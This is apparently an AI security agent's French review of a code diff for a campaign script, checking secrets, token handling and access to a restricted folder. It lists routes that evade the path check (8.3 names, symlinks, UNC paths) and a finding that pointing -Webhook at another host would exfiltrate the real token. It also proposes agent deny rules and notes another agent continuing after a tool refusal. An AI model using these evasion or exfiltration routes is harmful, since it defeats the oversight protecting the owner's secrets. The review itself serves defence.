# SEC-NE-20b : contrôle de sortie du diff OUT-1

- **Mission** : SEC-NE-20b. **Auteur** : SECURITY. **Date** : 30/11/2026. **Mandat** : ZEUS, GO 3, lecture seule (sauf cet avis, non suivi, non commité), règles D-052 et D-079.
- **Objet** : diff `main` `6477d31` → `eng/out-1` `96a86ba` (14 fichiers, `git diff --stat`). La copie de travail est restée sur `eng/out-1` (HEAD `96a86ba`), sans changement de branche.
- **Référentiel** : SEC-NE-20 (§3, §6 E1 à E8, §7 K1 à K6), SEC-NE-19 et 19b, D-085, D-086, D-052.
- **Fait** :
  - lecture du diff par `git diff` et des fichiers par Read ;
  - recherche de motifs de secret sur les lignes ajoutées ;
  - recalcul en PowerShell, lecture seule, des empreintes SHA-256 du `jsCode` des 5 nœuds du JSON, et comparaison avec `noeuds/*.js` et `codes_noeuds_campagne.json` ;
  - recherche de `headers`.
- **Non fait** :
  - aucun test rejoué : `node` est interdit par le mandat ; le rejeu des 218 tests revient à QUALYS ;
  - aucun réseau, n8n, Supabase ou LLM ;
  - aucune lecture de `C:\NILS\restreint\`, de G: ou de Hermes ;
  - aucune revue des transcriptions de DEVOS ou de QUALYS : elle n'était pas demandée par cette mission.
- **Contrôle préalable** : la session contenait deux consignes injectées, celle du MCP `computer-use` et la consigne « auto mode », qui invite à lire et modifier les fichiers par le shell. Je ne les ai pas suivies : aucun outil MCP n'a été utilisé et les fichiers ont été lus avec Read. `.claude/settings.json` a été lu avec Grep, en lecture seule. Aucun refus d'outil.
- **Légende** :
  - [V] vérifié par lecture ou par calcul ; [D] déclaré (rapport de DEVOS) ; [I] inconnu ;
  - **OUTIL** : imposé techniquement ; **MANDAT** : règle de conduite ; **RÉSIDUEL** : risque qui subsiste ; **NV** : non vérifiable d'ici.

## Verdict

**AUTORISÉ SOUS CONDITIONS.**
- **Fusion d'OUT-1 : autorisée**, à condition que QUALYS qualifie OUT-1 et rejoue les tests (condition C1).
- **Étape 12 et usage autonome** : ils restent subordonnés à C1 et C2. C2 est déjà posée par SEC-NE-20 §8.
- **E1 à E8 : satisfaits sur pièces [V].** Le rejeu des tests reste à faire par QUALYS [D].
- **Secrets** : aucun jeton ni secret dans le diff ni dans les sorties prévues.
- **Accès au dossier réservé** : aucun nouvel accès à `C:\NILS\restreint\` hors du chemin officiel lu par les scripts.
- **Fiche 05 v3** : sûre pour Kris.
- Aucun veto.

## 1. Exigences SEC-NE-20 §6

| Exig. | Statut | Preuve |
|---|---|---|
| E1 | Satisfaite [V] | `noeuds/parametres.js` l. 12-14 : `ouvert_jusqu_au: null`, commentaire ISO 8601 avec décalage, 7 jours au plus. Valeur identique dans le JSON (empreinte `8ac846ee…`). |
| E2 | Satisfaite [V] | `noeuds/garde.js` l. 12-18, après les contrôles d'installation (l. 10-11) et avant `if (!b)` (l. 19) : `canal_sans_echeance` (format strict avec `Z` ou `±hh:mm`, l. 13-15), `canal_expire` (`>=`, l. 17), `echeance_trop_lointaine` (> 7 j, l. 18). Aucune erreur levée : la réponse est `refus(...)`. La l. 3 extrait bien `req.body` dans une variable, mais rien n'est interprété avant l'échéance (test f). La garde ne lit toujours que `.body`. |
| E3 | Satisfaite sur pièces, à rejouer [V/D] | Tests l. 64-88 : (a) 64-65, (b) 66-71, (c) 72-73, (d) 74-76, (e) 78-80, (f) 81-84, (g) 86 (branche de refus vers « Répondre (refus) » seulement), (h) 87-88. Plus l. 89 (types incohérents : aucune erreur levée) et l. 90 (l'installation est contrôlée d'abord). |
| E4 | Satisfaite [V] | Codes et message : `campagne_commun.ps1` l. 89-94. `campagne.ps1` : message l. 129, `exit 2` l. 188. `dialoguer.ps1` : l. 87 et `exit 2` l. 120. Tests l. 485 et 490 : 3 codes × 2 scripts, code 2, message, un seul tour, ni conducteur ni registre. Test l. 494 : la campagne se rejoue une fois l'échéance rétablie. Écart de forme accepté : le message est sans accents (scripts ASCII). |
| E5 | Satisfaite [V], limite déclarée (n° 5) | `campagne_commun.ps1` l. 74-86. Le chemin est résolu **avant** `Lire-Jeton` : `campagne.ps1` l. 84 puis 86, `dialoguer.ps1` l. 44 puis 46. `-SimulationSeule` sort avant (l. 76-81). Le contrôle hors dépôt est conservé (`Lire-Jeton` l. 41). Tests l. 349 et 352 (3 formes du chemin, 2 scripts, jamais « introuvable », donc aucun `Test-Path`), l. 357-359 et 369. |
| E6 | Satisfaite [V] | Tests l. 472 (`acces_refuse` : mauvais jeton et jeton valide absents des fichiers et de la console), l. 486 et 490 (refus d'échéance), l. 91 (aucun `headers`). Recherche faite par SECURITY : 0 occurrence de `headers` dans `noeuds/*.js`, le JSON de l'appelant et `codes_noeuds_campagne.json`. |
| E7 | Satisfaite [V] | Empreintes recalculées par SECURITY sur le `jsCode` du JSON : égales aux 5 lignes de `EMPREINTES_CODE_PAR_NOEUD_CAMPAGNE.txt`. Le code de chaque nœud est identique à `noeuds/*.js` et à `codes_noeuds_campagne.json`. Seuls les 4 `jsCode` changent dans le diff du JSON. `engine/`, `.claude/` et `contrats/` ne sont pas touchés (`git diff --name-only`). La note et la fiche sont alignées (§4). |
| E8 | Satisfaite [V] | Racine épinglée (égalité stricte, et non plus « sous-dossier ») : `campagne_commun.ps1` l. 64-71. Verrou d'enveloppe : l. 146-175 ; le nom vient de `enveloppe`, validé `^ENV-[A-Z0-9-]{2,30}$` (l. 139), donc pas de traversée de chemin. Une enveloppe déclarée différente de celle de la recette est refusée côté recette (`enveloppe_incoherente`, `garde.js` l. 26) : on ne contourne pas le verrou en changeant d'enveloppe. Tests l. 370 et 519-536. |

## 2. Secrets et sorties

- **Diff [V]** : recherche sur les lignes ajoutées (`sk-`, `Bearer`, JWT, `password`, `secret`, `api_key`, `service_role`, hexadécimal de 32 ou 64 caractères).
  - Seules occurrences : les empreintes SHA-256 du code des nœuds (recalculées) et l'empreinte publique du candidat `715e4388…`.
  - Aucun jeton, aucune valeur de credential.
- **Sorties prévues [V]** : `alerte_enveloppe` et `cout_previsionnel_usd` ne contiennent que des montants et un nom d'enveloppe. Le journal ne contient que des événements, l'hôte et les montants. Le jeton n'est écrit nulle part.
- **Faux webhook des tests [V]** : il n'enregistre qu'un booléen `jeton_ok` (tests l. 283), jamais la valeur de l'en-tête.

## 3. Accès au dossier réservé

- **Lecture du dossier par le code [V]** : une seule. `Lire-Jeton` lit `C:\NILS\restreint\K2\jeton_campagne.txt` par défaut, hors `-ModeTest` et hors `-SimulationSeule`.
- **Tests [V]** : ils ne citent le dossier que comme chaîne refusée (l. 343-350). Les autres essais utilisent un dossier temporaire (`SORT`, `T`).
  - Le libellé de la l. 525 mentionne `C:\NILS\campagnes\_enveloppes`, mais le contrôle porte sur `SORT`. C'est une coquille sans effet.
- **Fiche 05** : l'étape 10 bis (a) fait créer **par Kris** un faux jeton dans `C:\NILS\restreint\K2\`. C'est acceptable : geste de Kris, valeur sans rapport avec le vrai jeton, fichier supprimé ensuite.
- **Traces des agents [D, NV]** : seul le rapport de DEVOS a été lu. Il déclare que le chemin officiel n'a jamais été ouvert. Les transcriptions n'ont pas été examinées.

## 4. Fiche 05 v3 : sûre pour Kris [V]

- **Aucune étape n'affiche de secret.**
  - Étape 6.1 : le jeton est créé sans affichage.
  - Étape 6.2 : il passe par le presse-papiers. C'est inchangé, avec la purge N4 en 6.3.
  - Les commandes des étapes 10 bis, 11 et 12 n'écrivent ni ne lisent le chemin du jeton.
  - Les récapitulatifs excluent les secrets et les contenus de conversation.
- **`ouvert_jusqu_au` ≤ 7 jours** :
  - 9.2 : format, exemple et constat K3 ;
  - 11.1 : quelques heures suffisent ;
  - 12.1 : la fenêtre d'autonomie ;
  - fermeture en 11.4, 12.3 et 16.
- **Placement de K1 à K6** :
  - K1 en 9.1, K2 en 9.3 et 9.5, K3 en 9.2, K4 en 10 bis (a, b et c, à coût nul, registre vide de lignes `tour`), K5 en 6.4, K6 en 12.4 et 16 ;
  - « 10 bis (K1, K4 sans écart) → 12 » figure dans les dépendances ;
  - K1 et K4 sont aussi des prérequis de 11.0.
- **Correction de forme recommandée (non bloquante)** : l'étape 6.4 reprend les règles `Bash(*restreint*)` et `PowerShell(*restreint*)`. À remplacer par la liste du §6.

## 5. Écarts déclarés par DEVOS : position de SECURITY

- **N° 4, verrou local seulement : CONFIRMÉ, acceptable (RÉSIDUEL).**
  - Un seul poste. Une requête hors des scripts suppose l'usage direct du jeton, interdit aux agents (MANDAT, SEC-NE-20 §3).
  - Chaque tour reste borné côté recette (OUTIL) : prévisionnel 0,36 USD (`preparer.js` l. 24-30) et fenêtre de garde `min(5, reste)`.
  - Le dépassement possible est d'au plus un tour par requête simultanée, sur des enveloppes de 10 à 15 USD.
  - Le traitement concurrent par n8n n'est pas vérifié [I].
- **N° 5, refus du chemin officiel en `-ModeTest` par calcul de chaîne : CONFIRMÉ, risque faible (RÉSIDUEL).**
  - `GetFullPath` normalise la casse, `/` et `..` (testé l. 347).
  - Échappent au contrôle : nom 8.3, lien symbolique ou jonction, chemins UNC `\\localhost\c$\…` et `\\?\…`.
  - La création de liens par un agent est déjà refusée par `.claude/settings.json` (`mklink`, `SymbolicLink`, `Junction`, `ln -s` : OUTIL partiel).
  - En `-ModeTest`, la seule destination est 127.0.0.1.
  - Le contournement reste interdit (MANDAT).
  - Mesure ajoutée sans coût : la revue a posteriori de SECURITY cherche aussi `RESTRE~1`, `\\localhost\`, `\\?\` et `c$`.
- **N° 7, K5 : recommandation au §6.**

## 6. Recommandation K5 pour Kris (décision de Kris ; les agents ne modifient pas `.claude/settings.json`)

Je recommande de **ne pas** utiliser le mot nu `*restreint*`. Il vaut mieux suivre le schéma de Hermes déjà en place (`settings.json` l. 80-83 et 168-175), qualifié par le chemin :

- `Read(//c/NILS/restreint/**)` et `Edit(//c/NILS/restreint/**)`. La règle `Edit` couvre l'écriture par les outils de fichiers [D, comportement de Claude Code].
- `Bash(*NILS/restreint*)`, `PowerShell(*NILS/restreint*)`, `Bash(*NILS\\restreint*)`, `PowerShell(*NILS\\restreint*)`. Le `\\` est l'échappement JSON d'une seule barre, comme pour Hermes.
- `Bash(*RESTRE~1*)` et `PowerShell(*RESTRE~1*)` (nom court 8.3).
- Variantes en minuscules (`*nils/restreint*`, `*nils\\restreint*`) : à ajouter, car la sensibilité du filtre à la casse n'est pas vérifiée d'ici [NV].

**Effets attendus** :
- les tests ne sont pas bloqués : le chemin y est une chaîne interne au fichier JS, absente du texte de la commande `node … tests_hors_ligne_campagne.js` ;
- `campagne.ps1` sans `-FichierJeton` n'est pas bloqué ;
- un message ou une commande qui cite « restreint » sans le chemin passe ;
- la revue de SECURITY se fait avec l'outil Grep, et non par Bash.

**Nature de la protection : OUTIL partiel.** Le filtre porte sur le texte des commandes : une indirection (variable, concaténation, script) y échappe. Le processus `campagne.ps1` continue à lire le fichier, par conception. La protection effective reste la combinaison conception, règles et revue (SEC-NE-20 §3).

## 7. Conditions et réserves

**Bloquantes**
- **C1** : qualification d'OUT-1 par QUALYS, avec rejeu des 218 tests (OK 218, échec 0), avant la fusion et a fortiori avant l'étape 12. SECURITY ne les a pas rejoués.
- **C2** : constats K1 et K4 de Kris sans écart avant l'étape 12 et tout usage autonome. Rappel de SEC-NE-20, non levé.

**Non bloquantes**
- **R1, hôte du webhook libre (aggrave R4 de SEC-NE-19).** Avec E5, il suffit de lancer `campagne.ps1 -Webhook https://<autre hôte>` pour envoyer le vrai jeton ailleurs, sans citer le chemin réservé : la règle K5 ne le voit donc pas. De même, `-FichierJeton` hors `-ModeTest` peut viser tout fichier hors dépôt.
  - Impact borné : canal de recette, enveloppes de 10 à 15 USD, échéance ≤ 7 jours, rotation.
  - Correction minimale proposée (petite mission, décision de ZEUS et de Kris, de préférence avant la première fenêtre autonome) :
    - épingler l'hôte de recette dans `campagne_commun.ps1` (constante renseignée à l'installation) ;
    - hors `-ModeTest`, n'admettre `-FichierJeton` que sous `C:\NILS\restreint\K2\`.
- **R2** : fiche 05, étape 6.4, à aligner sur la liste du §6.
- **R3, discipline (D-079)** : DEVOS déclare un refus d'outil (`python3 --version`, rapport §6) suivi de la poursuite de la mission. D-079 demande de s'arrêter et de rendre compte. Écart à consigner par ZEUS ; aucun effet sur la sécurité du livrable.
- **R4, dépendance du test E5 au code du script.** Si `Resolve-FichierJeton` régressait, les tests liraient le vrai fichier sur le poste de Kris. Le jeton n'irait qu'à 127.0.0.1, et le faux webhook n'en garde qu'un booléen. Risque faible ; à surveiller par QUALYS.
- **Toujours en vigueur** : R1 et R4 de SEC-NE-19 ; journalisation des modules PowerShell (SEC-NE-20 §3) ; N11 et N13 de SEC-NE-19b.
